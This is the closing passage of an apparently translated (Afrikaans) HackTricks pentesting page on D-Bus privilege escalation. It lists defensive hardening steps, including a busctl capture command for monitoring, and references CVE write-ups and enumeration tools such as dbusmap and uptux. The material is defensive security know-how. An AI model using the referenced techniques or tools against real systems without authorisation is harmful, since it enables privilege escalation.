* Vereis Polkit vir gevaarlike metodes – selfs *root* -instaanbedieners behoort die PID van die *oproeper* aan `polkit_authority_check_authorization_sync()` deur te gee, eerder as hul eie PID.
* Laat langlopende hulpprosesse hul voorregte laat vaar (gebruik `sd_pid_get_owner_uid()` om van naamruimtes te wissel nadat daar aan die bus gekoppel is).
* As jy nie ’n diens kan verwyder nie, *beperk* dit ten minste tot ’n toegewyde Unix-groep en beperk toegang in sy XML-beleid.
* Blou span: neem die stelselbus op met `busctl capture > /var/log/dbus_$(date +%F).pcapng` en voer dit in Wireshark in vir afwykingsopsporing.

---

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Voorregte-escalasie in USBCreator D-Bus op Ubuntu Desktop](https://unit42.paloaltonetworks.com/usbcreator-d-bus-privilege-escalation-in-ubuntu-desktop/)
- [2] [CVE-2024-45752: D-Bus-diens laat enige onbevoorregte gebruiker toe om konfigurasie te verander](https://github.com/PixlOne/logiops/issues/473)
- [3] [dde-api-proxy: Omseiling van verifikasie in Deepin se D-Bus-instaanbedienerdiens (CVE-2025-23222)](https://security.opensuse.org/2025/01/24/dde-api-proxy-privilege-escalation.html)
- [4] [D-Bus - Wikipedia](https://en.wikipedia.org/wiki/D-Bus)
- [5] [taviso/dbusmap - “Nmap vir D-Bus”](https://github.com/taviso/dbusmap)
- [6] [initstring/uptux](https://github.com/initstring/uptux)
- [7] [dbus.freedesktop.org - D-Bus-dokumentasie](http://dbus.freedesktop.org/doc/dbus-specification.html)

{{#include ../../banners/hacktricks-training.md}}
